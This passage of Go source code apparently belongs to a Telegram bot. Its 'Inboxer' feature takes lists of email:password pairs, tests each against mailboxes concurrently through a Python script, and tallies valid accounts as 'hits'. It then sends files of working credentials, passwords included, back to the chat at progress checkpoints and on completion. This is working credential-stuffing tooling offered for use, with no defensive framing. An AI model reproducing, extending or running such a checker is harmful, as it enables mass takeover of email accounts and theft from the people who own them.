		if sess, ok := inboxerSessions.Load(chatID); ok {
			if sess.(InboxerSession).Cancelled {
				cancelled = true
				break
			}
		}
		wg.Add(1)
		sem <- struct{}{}
		
		go func(idx int, credential string) {
			defer wg.Done()
			defer func() { <-sem }()
			
			parts := strings.SplitN(credential, ":", 2)
			if len(parts) != 2 {
				mu.Lock()
				errorCount++
				mu.Unlock()
				return
			}
			
			email := parts[0]
			password := parts[1]
			
			// Call Python inboxer
			cmd := exec.Command("venv/bin/python3",
				"inboxer.py", email, password)
			output, err := cmd.Output()
			
			mu.Lock()
			defer mu.Unlock()
			
			if err != nil {
				errorCount++
				return
			}
			
			var result map[string]interface{}
			if err := json.Unmarshal(output, &result); err != nil {
				errorCount++
				return
			}
			
			status, _ := result["status"].(string)
			if status == "valid" {
				services, _ := result["services"].([]interface{})
				
				if len(services) > 0 {
					// Get the detailed output (first service contains full details)
					details := services[0].(string)
					hits = append(hits, details)
				} else {
					// Still count as hit but with basic info
					hit := fmt.Sprintf("ACCOUNT: %s:%s\nStatus: Valid (no details)", email, password)
					hits = append(hits, hit)
				}
			} else if status == "invalid" {
				badCount++
			} else {
				errorCount++
			}
			
			// Update progress
			total := len(hits) + badCount + errorCount
			progress := float64(total) / float64(len(creds)) * 100
			
			if total%3 == 0 || total == len(creds) {
				progressBar := makeProgressBar(progress)
				updateText := fmt.Sprintf("📬 *Inboxer*\n\n📊 Total: %d\n✅ Hits: %d\n❌ Bad: %d\n⚠️ Errors: %d\n\n%s %.1f%%",
					len(creds), len(hits), badCount, errorCount, progressBar, progress)
				editMsgMarkdownWithCancel(bot, chatID, msgID, updateText, "inboxer_cancel")
			}
			
			// Send intermediate results at 20%, 40%, 60%, 80%
			checkpoints := []int{20, 40, 60, 80}
			for _, cp := range checkpoints {
				expectedTotal := (len(creds) * cp) / 100
				if total == expectedTotal && len(hits) > 0 {
					// Send intermediate file
					intermediateFile := fmt.Sprintf("/tmp/inboxer_%d_%d.txt", time.Now().Unix(), cp)
					os.WriteFile(intermediateFile, []byte(strings.Join(hits, "\n\n========================================\n\n")), 0644)
					doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(intermediateFile))
					doc.Caption = fmt.Sprintf("📤 *%d%% Progress*\n✅ Hits so far: %d", cp, len(hits))
					doc.ParseMode = "Markdown"
					bot.Send(doc)
					os.Remove(intermediateFile)
					break
				}
			}
		}(i, cred)
	}
	
	wg.Wait()
	
	// Delete progress message
	deleteMsg := tgbotapi.NewDeleteMessage(chatID, msgID)
	bot.Request(deleteMsg)
	
	// Send final results
	finalText := fmt.Sprintf("✅ *Inboxer Complete*\n\n📊 Total: %d\n✅ Hits: %d\n❌ Bad: %d\n⚠️ Errors: %d",
		len(creds), len(hits), badCount, errorCount)
	
	if cancelled {
		finalText = fmt.Sprintf("⛔ *Inboxer Cancelled*\n\n📊 Processed: %d/%d\n✅ Hits: %d\n❌ Bad: %d\n⚠️ Errors: %d",
			len(hits)+badCount+errorCount, len(creds), len(hits), badCount, errorCount)
	}
	
	if len(hits) > 0 {
		resultFile := fmt.Sprintf("/tmp/inboxer_%d.txt", time.Now().Unix())
		os.WriteFile(resultFile, []byte(strings.Join(hits, "\n\n========================================\n\n")), 0644)
		
		doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(resultFile))
		doc.Caption = fmt.Sprintf("%s\n\n📬 Inbox hits: %d", finalText, len(hits))
		doc.ParseMode = "Markdown"
		bot.Send(doc)
		os.Remove(resultFile)
	} else {
		msg := tgbotapi.NewMessage(chatID, finalText)
		msg.ParseMode = "Markdown"
		sendTextAndDelete(bot, msg)
	}
	
	inboxerSessions.Delete(chatID)
	userStates.Delete(chatID)
}
